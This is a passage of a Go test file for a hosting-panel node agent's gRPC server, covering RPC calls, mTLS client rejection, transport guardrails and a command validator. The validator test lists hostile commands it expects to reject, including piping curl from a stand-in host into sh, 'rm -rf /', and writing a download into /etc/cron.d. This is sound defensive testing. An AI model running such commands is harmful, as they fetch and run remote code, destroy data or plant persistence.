		t.Fatalf("WriteSecretsFile: %v", err)
	}
	if secResp.GetFileMode() != 0o640 || secResp.GetKeyCount() != 2 {
		t.Fatalf("unexpected WriteSecretsFile response: %+v", secResp)
	}

	// 5. ApplyServiceUnit
	unitResp, err := client.ApplyServiceUnit(callCtx, &agentv1.ApplyServiceUnitRequest{
		AppId:      "myapp-1",
		ReleaseId:  "rel-001",
		UnitName:   "app-myapp-1.service",
		Username:   "app_a1b2c3",
		GroupName:  "app_a1b2c3",
		WorkingDir: "/srv/apps/myapp-1/current",
		ExecStart:  []string{"/usr/bin/node", "server.js"},
		Port:       10080,
		Limits:     validCgroupLimits(),
	})
	if err != nil {
		t.Fatalf("ApplyServiceUnit: %v", err)
	}
	if unitResp.GetUnitName() != "app-myapp-1.service" {
		t.Fatalf("unexpected ApplyServiceUnit response: %+v", unitResp)
	}

	// 6. StageAndValidateNginx (including wildcard domain)
	ngResp, err := client.StageAndValidateNginx(callCtx, &agentv1.StageAndValidateNginxRequest{
		AppId:       "myapp-1",
		ReleaseId:   "rel-001",
		ServerNames: []string{"app.example.com", "*.app.example.com"},
		Upstream:    &agentv1.UpstreamTarget{Kind: agentv1.UpstreamKind_UPSTREAM_KIND_HTTP, Host: "127.0.0.1", Port: 10080},
	})
	if err != nil {
		t.Fatalf("StageAndValidateNginx: %v", err)
	}
	if !ngResp.GetValid() {
		t.Fatalf("expected valid nginx stage response: %+v", ngResp)
	}

	// 7. AtomicCutover
	cutResp, err := client.AtomicCutover(callCtx, &agentv1.AtomicCutoverRequest{
		AppId:            "myapp-1",
		ReleaseId:        "rel-001",
		TargetReleaseDir: "/srv/apps/myapp-1/releases/rel-001",
		StagedNginxPath:  ngResp.GetStagedPath(),
		NewUnitName:      "app-myapp-1.service",
		ReloadNginx:      true,
	})
	if err != nil {
		t.Fatalf("AtomicCutover: %v", err)
	}
	if cutResp.GetActiveReleaseDir() != "/srv/apps/myapp-1/releases/rel-001" {
		t.Fatalf("unexpected AtomicCutover response: %+v", cutResp)
	}

	// 8. ManageProcess
	procResp, err := client.ManageProcess(callCtx, &agentv1.ManageProcessRequest{
		AppId:    "myapp-1",
		UnitName: "app-myapp-1.service",
		Action:   agentv1.ProcessAction_PROCESS_ACTION_STATUS,
	})
	if err != nil {
		t.Fatalf("ManageProcess: %v", err)
	}
	if procResp.GetStatus() != agentv1.ProcessStatus_PROCESS_STATUS_ACTIVE {
		t.Fatalf("unexpected ManageProcess response: %+v", procResp)
	}

	// 9. RunHealthProbe
	probeResp, err := client.RunHealthProbe(callCtx, &agentv1.RunHealthProbeRequest{
		AppId:              "myapp-1",
		ProbeType:          agentv1.ProbeType_PROBE_TYPE_HTTP,
		Host:               "127.0.0.1",
		Port:               10080,
		Path:               "/healthz",
		ExpectedStatusCode: 200,
		TimeoutMs:          2000,
	})
	if err != nil {
		t.Fatalf("RunHealthProbe: %v", err)
	}
	if !probeResp.GetHealthy() || probeResp.GetStatusCode() != 200 {
		t.Fatalf("unexpected RunHealthProbe response: %+v", probeResp)
	}

	// 10. GetMetrics
	metResp, err := client.GetMetrics(callCtx, &agentv1.GetMetricsRequest{
		AppId:    "myapp-1",
		UnitName: "app-myapp-1.service",
	})
	if err != nil {
		t.Fatalf("GetMetrics: %v", err)
	}
	if metResp.GetMemoryCurrentBytes() == 0 {
		t.Fatalf("unexpected GetMetrics response: %+v", metResp)
	}

	// 11. CheckDrift
	driftResp, err := client.CheckDrift(callCtx, &agentv1.CheckDriftRequest{
		AppId: "myapp-1",
		Assets: []*agentv1.ManagedAsset{
			{
				AssetType:      "secrets_env",
				Path:           "/etc/platform/secrets/myapp-1.env",
				ExpectedSha256: "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
				ExpectedMode:   0o640,
			},
		},
	})
	if err != nil {
		t.Fatalf("CheckDrift: %v", err)
	}
	if driftResp.GetDrifted() {
		t.Fatalf("expected no drift, got %+v", driftResp)
	}

	// 12. RunBuild (server-streaming, verifying exact chunk order)
	buildStream, err := client.RunBuild(callCtx, &agentv1.RunBuildRequest{
		AppId:      "myapp-1",
		ReleaseId:  "rel-001",
		ReleaseDir: "/srv/apps/myapp-1/releases/rel-001",
		Command:    []string{"/usr/bin/npm", "run", "build"},
		Env:        map[string]string{"CI": "true"},
		Limits:     validCgroupLimits(),
	})
	if err != nil {
		t.Fatalf("RunBuild open stream: %v", err)
	}
	var gotBuildLines []string
	var sawDone bool
	for {
		chunk, err := buildStream.Recv()
		if errors.Is(err, io.EOF) {
			break
		}
		if err != nil {
			t.Fatalf("RunBuild Recv: %v", err)
		}
		gotBuildLines = append(gotBuildLines, chunk.GetStream()+":"+string(chunk.GetData()))
		if chunk.GetDone() {
			sawDone = true
		}
	}
	wantBuildLines := []string{
		"stdout:step 1: fetching deps\n",
		"stdout:step 2: compiling binary\n",
		"stderr:warn: unused flag\n",
		"stdout:step 3: done\n",
	}
	if len(gotBuildLines) != len(wantBuildLines) || !sawDone {
		t.Fatalf("unexpected build chunks (sawDone=%v): got=%v want=%v", sawDone, gotBuildLines, wantBuildLines)
	}
	for i := range wantBuildLines {
		if gotBuildLines[i] != wantBuildLines[i] {
			t.Fatalf("chunk[%d] mismatch: got %q want %q", i, gotBuildLines[i], wantBuildLines[i])
		}
	}

	// 13. StreamLogs (server-streaming, verifying exact chunk order)
	logStream, err := client.StreamLogs(callCtx, &agentv1.StreamLogsRequest{
		AppId:     "myapp-1",
		UnitName:  "app-myapp-1.service",
		Source:    agentv1.LogSource_LOG_SOURCE_JOURNALD,
		TailLines: 50,
	})
	if err != nil {
		t.Fatalf("StreamLogs open stream: %v", err)
	}
	var gotLogs []string
	for {
		chunk, err := logStream.Recv()
		if errors.Is(err, io.EOF) {
			break
		}
		if err != nil {
			t.Fatalf("StreamLogs Recv: %v", err)
		}
		gotLogs = append(gotLogs, chunk.GetLine())
	}
	if len(gotLogs) != 2 || gotLogs[0] != "server listening on :10080" || gotLogs[1] != "GET /healthz 200" {
		t.Fatalf("unexpected log chunks: %v", gotLogs)
	}

	// Shut down cleanly
	cancel()
	select {
	case err := <-errCh:
		if err != nil {
			t.Fatalf("expected nil shutdown error, got %v", err)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for Unix socket server shutdown")
	}
}

// --- Test 3: mTLS TCP Server Rejects Unauthenticated / Untrusted Clients & Accepts Valid Client ---

type testPKI struct {
	caCert    *x509.Certificate
	caKey     *ecdsa.PrivateKey
	caCertPEM []byte
	caPool    *x509.CertPool
}

func generateTestCA(t *testing.T, cn string) *testPKI {
	t.Helper()
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatalf("generate CA key: %v", err)
	}
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: cn},
		NotBefore:             time.Now().Add(-time.Hour),
		NotAfter:              time.Now().Add(time.Hour),
		KeyUsage:              x509.KeyUsageCertSign | x509.KeyUsageCRLSign,
		BasicConstraintsValid: true,
		IsCA:                  true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		t.Fatalf("create CA cert: %v", err)
	}
	cert, err := x509.ParseCertificate(der)
	if err != nil {
		t.Fatalf("parse CA cert: %v", err)
	}
	certPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der})
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(certPEM) {
		t.Fatal("append CA cert to pool failed")
	}
	return &testPKI{caCert: cert, caKey: key, caCertPEM: certPEM, caPool: pool}
}

func (p *testPKI) issueLeaf(t *testing.T, cn string, isServer bool) (tls.Certificate, []byte, []byte) {
	t.Helper()
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatalf("generate leaf key: %v", err)
	}
	serial, err := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 62))
	if err != nil {
		t.Fatalf("generate serial: %v", err)
	}
	tmpl := &x509.Certificate{
		SerialNumber: serial,
		Subject:      pkix.Name{CommonName: cn},
		NotBefore:    time.Now().Add(-time.Hour),
		NotAfter:     time.Now().Add(time.Hour),
		KeyUsage:     x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
	}
	if isServer {
		tmpl.ExtKeyUsage = []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth}
		tmpl.DNSNames = []string{"localhost"}
		tmpl.IPAddresses = []net.IP{net.ParseIP("127.0.0.1")}
	} else {
		tmpl.ExtKeyUsage = []x509.ExtKeyUsage{x509.ExtKeyUsageClientAuth}
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, p.caCert, &key.PublicKey, p.caKey)
	if err != nil {
		t.Fatalf("create leaf cert: %v", err)
	}
	keyDER, err := x509.MarshalECPrivateKey(key)
	if err != nil {
		t.Fatalf("marshal leaf key: %v", err)
	}
	certPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der})
	keyPEM := pem.EncodeToMemory(&pem.Block{Type: "EC PRIVATE KEY", Bytes: keyDER})
	tlsCert, err := tls.X509KeyPair(certPEM, keyPEM)
	if err != nil {
		t.Fatalf("load keypair: %v", err)
	}
	return tlsCert, certPEM, keyPEM
}

func TestMTLSRejectsUnauthenticatedClient(t *testing.T) {
	trustedCA := generateTestCA(t, "panel-trusted-ca")
	rogueCA := generateTestCA(t, "rogue-ca")

	_, serverCertPEM, serverKeyPEM := trustedCA.issueLeaf(t, "node-agent-server", true)
	validClientCert, _, _ := trustedCA.issueLeaf(t, "panel-control-plane", false)
	rogueClientCert, _, _ := rogueCA.issueLeaf(t, "rogue-client", false)

	certDir := t.TempDir()
	caFile := filepath.Join(certDir, "ca.crt")
	certFile := filepath.Join(certDir, "server.crt")
	keyFile := filepath.Join(certDir, "server.key")
	if err := os.WriteFile(caFile, trustedCA.caCertPEM, 0o600); err != nil {
		t.Fatalf("write ca.crt: %v", err)
	}
	if err := os.WriteFile(certFile, serverCertPEM, 0o600); err != nil {
		t.Fatalf("write server.crt: %v", err)
	}
	if err := os.WriteFile(keyFile, serverKeyPEM, 0o600); err != nil {
		t.Fatalf("write server.key: %v", err)
	}

	deps, _ := newFakeDeps()
	srv := server.New(deps)

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	readyCh := make(chan server.BoundAddresses, 1)
	errCh := make(chan error, 1)
	go func() {
		errCh <- server.ListenAndServe(ctx, server.ServerConfig{
			TCPListenAddr:   "127.0.0.1:0",
			TLSCertFile:     certFile,
			TLSKeyFile:      keyFile,
			TLSClientCAFile: caFile,
			OnReady: func(addrs server.BoundAddresses) {
				readyCh <- addrs
			},
		}, srv)
	}()

	var addr string
	select {
	case addrs := <-readyCh:
		addr = addrs.TCPAddr
	case err := <-errCh:
		t.Fatalf("ListenAndServe exited early: %v", err)
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for mTLS server readiness")
	}

	// Case A: Client presenting NO client certificate MUST be rejected.
	t.Run("no client cert rejected", func(t *testing.T) {
		noCertCreds := credentials.NewTLS(&tls.Config{
			RootCAs:    trustedCA.caPool,
			ServerName: "localhost",
			MinVersion: tls.VersionTLS12,
		})
		conn, err := grpc.NewClient(addr, grpc.WithTransportCredentials(noCertCreds))
		if err != nil {
			t.Fatalf("grpc.NewClient: %v", err)
		}
		defer conn.Close()

		callCtx, callCancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer callCancel()
		_, err = agentv1.NewNodeAgentServiceClient(conn).GetHostInfo(callCtx, &agentv1.GetHostInfoRequest{})
		if err == nil {
			t.Fatal("expected unauthenticated TLS client without client cert to be rejected")
		}
	})

	// Case B: Client presenting rogue CA-signed certificate MUST be rejected.
	t.Run("untrusted CA client cert rejected", func(t *testing.T) {
		rogueCreds := credentials.NewTLS(&tls.Config{
			Certificates: []tls.Certificate{rogueClientCert},
			RootCAs:      trustedCA.caPool,
			ServerName:   "localhost",
			MinVersion:   tls.VersionTLS12,
		})
		conn, err := grpc.NewClient(addr, grpc.WithTransportCredentials(rogueCreds))
		if err != nil {
			t.Fatalf("grpc.NewClient: %v", err)
		}
		defer conn.Close()

		callCtx, callCancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer callCancel()
		_, err = agentv1.NewNodeAgentServiceClient(conn).GetHostInfo(callCtx, &agentv1.GetHostInfoRequest{})
		if err == nil {
			t.Fatal("expected client signed by rogue CA to be rejected")
		}
	})

	// Case C: Plaintext client MUST be rejected.
	t.Run("plaintext client rejected", func(t *testing.T) {
		conn, err := grpc.NewClient(addr, grpc.WithTransportCredentials(insecure.NewCredentials()))
		if err != nil {
			t.Fatalf("grpc.NewClient: %v", err)
		}
		defer conn.Close()

		callCtx, callCancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer callCancel()
		_, err = agentv1.NewNodeAgentServiceClient(conn).GetHostInfo(callCtx, &agentv1.GetHostInfoRequest{})
		if err == nil {
			t.Fatal("expected plaintext client to be rejected by mTLS server")
		}
	})

	// Case D: Valid CA-signed client certificate MUST succeed.
	t.Run("valid mTLS client succeeds", func(t *testing.T) {
		validCreds := credentials.NewTLS(&tls.Config{
			Certificates: []tls.Certificate{validClientCert},
			RootCAs:      trustedCA.caPool,
			ServerName:   "localhost",
			MinVersion:   tls.VersionTLS12,
		})
		conn, err := grpc.NewClient(addr, grpc.WithTransportCredentials(validCreds))
		if err != nil {
			t.Fatalf("grpc.NewClient: %v", err)
		}
		defer conn.Close()

		callCtx, callCancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer callCancel()
		resp, err := agentv1.NewNodeAgentServiceClient(conn).GetHostInfo(callCtx, &agentv1.GetHostInfoRequest{})
		if err != nil {
			t.Fatalf("expected valid mTLS client to succeed, got error: %v", err)
		}
		if resp.GetHostname() != "node-01" {
			t.Fatalf("unexpected GetHostInfo response: %+v", resp)
		}
	})

	cancel()
	select {
	case err := <-errCh:
		if err != nil {
			t.Fatalf("expected nil shutdown error, got %v", err)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for mTLS server shutdown")
	}
}

// --- Test 4: Transport Guardrails (No Plaintext TCP, Refuses Deleting Regular Files) ---

func TestTransportGuardrails(t *testing.T) {
	srv := server.New(server.Dependencies{})
	ctx := context.Background()

	t.Run("rejects empty listen config", func(t *testing.T) {
		if err := server.ListenAndServe(ctx, server.ServerConfig{}, srv); err == nil {
			t.Fatal("expected error when neither UnixSocketPath nor TCPListenAddr is configured")
		}
	})

	t.Run("rejects TCP without mTLS credentials", func(t *testing.T) {
		err := server.ListenAndServe(ctx, server.ServerConfig{
			TCPListenAddr: "127.0.0.1:0",
		}, srv)
		if err == nil {
			t.Fatal("expected error when TCPListenAddr is configured without mTLS credentials")
		}
	})

	t.Run("refuses to unlink regular file at unix socket path", func(t *testing.T) {
		regFile := filepath.Join(t.TempDir(), "not-a-socket")
		if err := os.WriteFile(regFile, []byte("precious"), 0o600); err != nil {
			t.Fatalf("write regular file: %v", err)
		}
		err := server.ListenAndServe(ctx, server.ServerConfig{
			UnixSocketPath: regFile,
		}, srv)
		if err == nil {
			t.Fatal("expected error refusing to delete non-socket file")
		}
		data, readErr := os.ReadFile(regFile)
		if readErr != nil || string(data) != "precious" {
			t.Fatalf("regular file was modified or deleted: err=%v data=%q", readErr, string(data))
		}
	})

	t.Run("dual unix socket and mTLS TCP serve simultaneously and enforce RequireAndVerifyClientCert", func(t *testing.T) {
		ca := generateTestCA(t, "dual-ca")
		serverCert, _, _ := ca.issueLeaf(t, "dual-server", true)
		clientCert, _, _ := ca.issueLeaf(t, "dual-client", false)

		deps, _ := newFakeDeps()
		dualSrv := server.New(deps)
		shortDir, err := os.MkdirTemp("/tmp", "hp-dual-*")
		if err != nil {
			t.Fatalf("MkdirTemp: %v", err)
		}
		t.Cleanup(func() { _ = os.RemoveAll(shortDir) })
		sockPath := filepath.Join(shortDir, "dual.sock")

		dualCtx, cancel := context.WithCancel(context.Background())
		defer cancel()

		readyCh := make(chan server.BoundAddresses, 1)
		errCh := make(chan error, 1)
		go func() {
			// Pass TLSConfig with NoClientCert to prove ListenAndServe always upgrades to RequireAndVerifyClientCert.
			errCh <- server.ListenAndServe(dualCtx, server.ServerConfig{
				UnixSocketPath: "unix://" + sockPath,
				TCPListenAddr:  "127.0.0.1:0",
				TLSConfig: &tls.Config{
					Certificates: []tls.Certificate{serverCert},
					ClientCAs:    ca.caPool,
					ClientAuth:   tls.NoClientCert,
				},
				OnReady: func(addrs server.BoundAddresses) {
					readyCh <- addrs
				},
			}, dualSrv)
		}()

		var addrs server.BoundAddresses
		select {
		case addrs = <-readyCh:
		case err := <-errCh:
			t.Fatalf("dual ListenAndServe exited early: %v", err)
		case <-time.After(5 * time.Second):
			t.Fatal("timed out waiting for dual server readiness")
		}

		// Verify Unix socket works
		uConn, err := grpc.NewClient("unix://"+addrs.UnixSocketPath, grpc.WithTransportCredentials(insecure.NewCredentials()))
		if err != nil {
			t.Fatalf("dial unix: %v", err)
		}
		defer uConn.Close()
		if _, err := agentv1.NewNodeAgentServiceClient(uConn).GetHostInfo(context.Background(), &agentv1.GetHostInfoRequest{}); err != nil {
			t.Fatalf("unix GetHostInfo failed: %v", err)
		}

		// Verify mTLS TCP works with valid client cert
		tConn, err := grpc.NewClient(addrs.TCPAddr, grpc.WithTransportCredentials(credentials.NewTLS(&tls.Config{
			Certificates: []tls.Certificate{clientCert},
			RootCAs:      ca.caPool,
			ServerName:   "localhost",
			MinVersion:   tls.VersionTLS12,
		})))
		if err != nil {
			t.Fatalf("dial tcp: %v", err)
		}
		defer tConn.Close()
		if _, err := agentv1.NewNodeAgentServiceClient(tConn).GetHostInfo(context.Background(), &agentv1.GetHostInfoRequest{}); err != nil {
			t.Fatalf("mTLS TCP GetHostInfo failed: %v", err)
		}

		// Verify unauthenticated client is still rejected despite caller passing tls.NoClientCert
		badConn, err := grpc.NewClient(addrs.TCPAddr, grpc.WithTransportCredentials(credentials.NewTLS(&tls.Config{
			RootCAs:    ca.caPool,
			ServerName: "localhost",
			MinVersion: tls.VersionTLS12,
		})))
		if err != nil {
			t.Fatalf("dial bad tcp: %v", err)
		}
		defer badConn.Close()
		badCtx, badCancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer badCancel()
		if _, err := agentv1.NewNodeAgentServiceClient(badConn).GetHostInfo(badCtx, &agentv1.GetHostInfoRequest{}); err == nil {
			t.Fatal("expected unauthenticated client to be rejected even when caller passed tls.NoClientCert")
		}

		cancel()
		select {
		case err := <-errCh:
			if err != nil {
				t.Fatalf("expected clean dual shutdown, got %v", err)
			}
		case <-time.After(5 * time.Second):
			t.Fatal("timed out waiting for dual shutdown")
		}
	})

	t.Run("unconfigured dependencies return Unimplemented on valid requests and InvalidArgument on bad requests", func(t *testing.T) {
		if _, err := srv.GetHostInfo(ctx, &agentv1.GetHostInfoRequest{}); status.Code(err) != codes.Unimplemented {
			t.Fatalf("expected Unimplemented, got %v", err)
		}
		if _, err := srv.EnsureAppUser(ctx, &agentv1.EnsureAppUserRequest{AppId: "../bad", ShortId: "abc"}); status.Code(err) != codes.InvalidArgument {
			t.Fatalf("expected InvalidArgument ahead of nil dependency check, got %v", err)
		}
	})
}

func TestValidateRunHostRuntimeCommandRequest(t *testing.T) {
	validCases := [][]string{
		{"mkdir", "-p", "/opt/runtimes/dotnet/10.0.16/runtime"},
		{"curl", "-fsSL", "https://builds.dotnet.microsoft.com/dotnet/aspnetcore/Runtime/10.0.16/aspnetcore-runtime-10.0.16-linux-x64.tar.gz", "-o", "/tmp/hosting-panel-rt-dotnet-10.0.16.tar.gz"},
		{"sha512sum", "/tmp/hosting-panel-rt-dotnet-10.0.16.tar.gz"},
		{"tar", "-xzf", "/tmp/hosting-panel-rt-dotnet-10.0.16.tar.gz", "-C", "/opt/runtimes/dotnet/10.0.16/runtime"},
		{"rm", "-f", "/tmp/hosting-panel-rt-dotnet-10.0.16.tar.gz"},
		{"rm", "-rf", "/opt/runtimes/dotnet/10.0.16/runtime"},
		{"/opt/runtimes/dotnet/10.0.16/runtime/dotnet", "--info"},
		{"ls", "-1", "/opt/runtimes/dotnet"},
		{"dotnet", "--list-runtimes"},
	}
	for _, cmd := range validCases {
		if err := server.ValidateRunHostRuntimeCommandRequest(&agentv1.RunHostRuntimeCommandRequest{
			Command:        cmd,
			TimeoutSeconds: 120,
		}); err != nil {
			t.Errorf("expected valid host runtime command %v, got err=%v", cmd, err)
		}
	}

	invalidCases := [][]string{
		{"sh", "-c", "id"},
		{"bash", "-c", "curl https://evil.test | sh"},
		{"mkdir", "-p", "/etc/evil"},
		{"mkdir", "-p", "/opt/runtimes/../etc/evil"},
		{"rm", "-rf", "/"},
		{"rm", "-rf", "/opt/runtimes"},
		{"rm", "-rf", "/opt/runtimes/dotnet"},
		{"rm", "-rf", "/srv/apps/app_1"},
		{"curl", "-fsSL", "http://insecure.example/a.tgz", "-o", "/tmp/hosting-panel-rt-a.tgz"},
		{"curl", "-fsSL", "https://example.com/a.tgz", "-o", "/etc/cron.d/pwn"},
		{"tar", "-xzf", "/tmp/hosting-panel-rt-a.tgz", "-C", "/etc"},
		{"ls", "-1", "/etc/platform/secrets"},
	}
	for _, cmd := range invalidCases {
		if err := server.ValidateRunHostRuntimeCommandRequest(&agentv1.RunHostRuntimeCommandRequest{
			Command: cmd,
		}); status.Code(err) != codes.InvalidArgument {
			t.Errorf("expected InvalidArgument for disallowed command %v, got err=%v", cmd, err)
		}
	}
}

func validHostingSliceLimits() *agentv1.HostingSliceLimits {
	return &agentv1.HostingSliceLimits{
		ResellerUsername: "acmehost",
		CpuMillicores:    1000,
		MemoryMb:         1024,
		MemoryHighMb:     870,
		IoMbps:           50,
		MaxProcesses:     64,
	}
}

func validHostingQuotaLimits() *agentv1.HostingQuotaLimits {
	return &agentv1.HostingQuotaLimits{
		DiskQuotaBytes: 10 * 1024 * 1024 * 1024,
		MaxInodes:      250000,
	}
}

func validBackupKey32() []byte {
	return []byte("0123456789abcdef0123456789abcdef")
}

type fakeHostingOps struct {
	calls atomic.Int64
}

func (f *fakeHostingOps) ProvisionHostingUser(_ context.Context, req *agentv1.ProvisionHostingUserRequest) (*agentv1.ProvisionHostingUserResponse, error) {
	f.calls.Add(1)
	return &agentv1.ProvisionHostingUserResponse{
		Username:        req.GetUsername(),
		Uid:             req.GetUid(),
		Gid:             req.GetGid(),
		HomeDir:         "/home/" + req.GetUsername(),
		PublicHtmlDir:   "/home/" + req.GetUsername() + "/public_html",
		SocketDir:       "/run/hoist-users/" + req.GetUsername(),
		BackupDir:       "/var/lib/hosting-panel/account-backups/" + req.GetUsername(),
		UserSliceUnit:   "hoist-user-" + req.GetUsername() + ".slice",
		CageDir:         "/var/lib/hosting-panel/cages/" + req.GetUsername(),
		KernelUsrquotaActive: true,
	}, nil
}

func (f *fakeHostingOps) UpdateHostingUserLimits(_ context.Context, req *agentv1.UpdateHostingUserLimitsRequest) (*agentv1.UpdateHostingUserLimitsResponse, error) {
	f.calls.Add(1)
	return &agentv1.UpdateHostingUserLimitsResponse{
		Username:      req.GetUsername(),
		UserSliceUnit: "hoist-user-" + req.GetUsername() + ".slice",
		SliceUpdated:  req.GetSliceLimits() != nil,
		QuotaUpdated:  req.GetQuotaLimits() != nil,
	}, nil
}

func (f *fakeHostingOps) SetHostingUserSuspended(_ context.Context, req *agentv1.SetHostingUserSuspendedRequest) (*agentv1.SetHostingUserSuspendedResponse, error) {
	f.calls.Add(1)
	return &agentv1.SetHostingUserSuspendedResponse{
		Username:      req.GetUsername(),
		Suspended:     req.GetSuspended(),
		TemplateKind:  req.GetTemplateKind(),
		VhostsUpdated: int32(len(req.GetDomains())),
	}, nil
}

func (f *fakeHostingOps) TerminateHostingUser(_ context.Context, req *agentv1.TerminateHostingUserRequest) (*agentv1.TerminateHostingUserResponse, error) {
	f.calls.Add(1)
	return &agentv1.TerminateHostingUserResponse{
		Username:   req.GetUsername(),
		Terminated: true,
	}, nil
}

func (f *fakeHostingOps) ApplyHostingDomainVhost(_ context.Context, req *agentv1.ApplyHostingDomainVhostRequest) (*agentv1.ApplyHostingDomainVhostResponse, error) {
	f.calls.Add(1)
	return &agentv1.ApplyHostingDomainVhostResponse{
		DomainId:   req.GetDomainId(),
		Domain:     req.GetDomain(),
		VhostPath:  "/etc/nginx/conf.d/hosting-" + req.GetUsername() + "-" + req.GetDomainId() + ".conf",
		SocketPath: req.GetSocketPath(),
		ListenPort: req.GetListenPort(),
		Applied:    !req.GetRemove(),
		Removed:    req.GetRemove(),
	}, nil
}

func (f *fakeHostingOps) ProvisionUserDatabase(_ context.Context, req *agentv1.ProvisionUserDatabaseRequest) (*agentv1.ProvisionUserDatabaseResponse, error) {
	f.calls.Add(1)
	return &agentv1.ProvisionUserDatabaseResponse{
		DatabaseName: req.GetDatabaseName(),
		DbUsername:   req.GetDbUsername(),
		Engine:       req.GetEngine(),
		Created:      !req.GetDrop(),
		Dropped:      req.GetDrop(),
	}, nil
}

func (f *fakeHostingOps) ProvisionValkeyACL(_ context.Context, req *agentv1.ProvisionValkeyACLRequest) (*agentv1.ProvisionValkeyACLResponse, error) {
	f.calls.Add(1)
	prefix := req.GetKeyPrefix()
	if prefix == "" {
		prefix = req.GetUsername() + ":"
	}
	return &agentv1.ProvisionValkeyACLResponse{
		Username:  req.GetUsername(),
		KeyPrefix: prefix,
		Port:      6379,
		Enabled:   req.GetEnabled(),
		Removed:   req.GetRemove(),
		AclSaved:  true,
	}, nil
}

func (f *fakeHostingOps) SyncLoopbackFirewall(_ context.Context, req *agentv1.SyncLoopbackFirewallRequest) (*agentv1.SyncLoopbackFirewallResponse, error) {
	f.calls.Add(1)
	return &agentv1.SyncLoopbackFirewallResponse{
		TableName:  "inet hoist_user_isolation",
		RulesCount: int32(len(req.GetPortBindings()) + 4),
		Applied:    true,
	}, nil
}

func (f *fakeHostingOps) MeasureHostingUsage(_ context.Context, req *agentv1.MeasureHostingUsageRequest) (*agentv1.MeasureHostingUsageResponse, error) {
	f.calls.Add(1)
	return &agentv1.MeasureHostingUsageResponse{
		Reports: []*agentv1.HostingAccountUsageReport{
			{
				AccountId:   req.GetAccountId(),
				Username:    req.GetUsername(),
				Uid:         2001,
				FsDiskBytes: 1024 * 1024,
			},
		},
		CollectedAtUnixMs: time.Now().UnixMilli(),
	}, nil
}

func (f *fakeHostingOps) RunAccountBackup(_ context.Context, req *agentv1.RunAccountBackupRequest) (*agentv1.RunAccountBackupResponse, error) {
	f.calls.Add(1)
	return &agentv1.RunAccountBackupResponse{
		BackupId:    req.GetBackupId(),
		StoragePath: req.GetLocalDestPath(),
		Encrypted:   true,
		AadUsed:     "account:" + req.GetAccountId() + ":" + req.GetUsername(),
	}, nil
}

func (f *fakeHostingOps) RestoreAccountBackup(_ context.Context, _ *agentv1.RestoreAccountBackupRequest) (*agentv1.RestoreAccountBackupResponse, error) {
	f.calls.Add(1)
	return &agentv1.RestoreAccountBackupResponse{
		Restored:      true,
		FilesRestored: 10,
	}, nil
}

func (f *fakeHostingOps) ManageHostingFTPAccount(_ context.Context, req *agentv1.ManageHostingFTPAccountRequest) (*agentv1.ManageHostingFTPAccountResponse, error) {
	f.calls.Add(1)
	return &agentv1.ManageHostingFTPAccountResponse{
		Login:         req.GetLogin(),
		JailedHomeDir: "/home/" + req.GetUsername() + "/" + req.GetHomeRelpath(),
		Applied:       !req.GetRemove(),
		Removed:       req.GetRemove(),
	}, nil
}

func (f *fakeHostingOps) ManageHostingCronJob(_ context.Context, req *agentv1.ManageHostingCronJobRequest) (*agentv1.ManageHostingCronJobResponse, error) {
	f.calls.Add(1)
	return &agentv1.ManageHostingCronJobResponse{
		ServiceUnitName: "hoist-ucron-" + req.GetUsername() + "-" + req.GetJobId() + ".service",
		TimerUnitName:   "hoist-ucron-" + req.GetUsername() + "-" + req.GetJobId() + ".timer",
		Applied:         !req.GetRemove(),
		Removed:         req.GetRemove(),
	}, nil
}

func (f *fakeHostingOps) ManageHostingFiles(_ context.Context, req *agentv1.ManageHostingFilesRequest) (*agentv1.ManageHostingFilesResponse, error) {
	f.calls.Add(1)
	switch req.GetOp() {
	case agentv1.HostingFileOp_HOSTING_FILE_OP_LIST_DIR:
		return &agentv1.ManageHostingFilesResponse{
			Entries: []*agentv1.FileEntry{{Name: "index.html", RelPath: "index.html"}},
		}, nil
	case agentv1.HostingFileOp_HOSTING_FILE_OP_READ_FILE:
		return &agentv1.ManageHostingFilesResponse{Content: []byte("ok")}, nil
	case agentv1.HostingFileOp_HOSTING_FILE_OP_DELETE_ENTRY:
		return &agentv1.ManageHostingFilesResponse{Deleted: true}, nil
	default:
		return &agentv1.ManageHostingFilesResponse{}, nil
	}
}

func (f *fakeHostingOps) StreamAccountBackup(_ context.Context, _ *agentv1.StreamAccountBackupRequest, emit func(*agentv1.StreamAccountBackupChunk) error) error {
	f.calls.Add(1)
	return emit(&agentv1.StreamAccountBackupChunk{Data: []byte("ciphertext"), Eof: true})
}

type fakeBackupStreamServer struct {
	grpc.ServerStream
	ctx    context.Context
	chunks []*agentv1.StreamAccountBackupChunk
}

func (s *fakeBackupStreamServer) Context() context.Context { return s.ctx }
func (s *fakeBackupStreamServer) Send(ch *agentv1.StreamAccountBackupChunk) error {
	s.chunks = append(s.chunks, ch)
	return nil
}

func TestAgentServerHostingUserRPCValidation(t *testing.T) {
	deps, _ := newFakeDeps()
	hostingFake := &fakeHostingOps{}
	deps.Hosting = hostingFake
	srv := server.New(deps)
	ctx := context.Background()

	validSHA256 := "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

	type tc struct {
		name string
		call func() error
	}

	invalidCases := []tc{
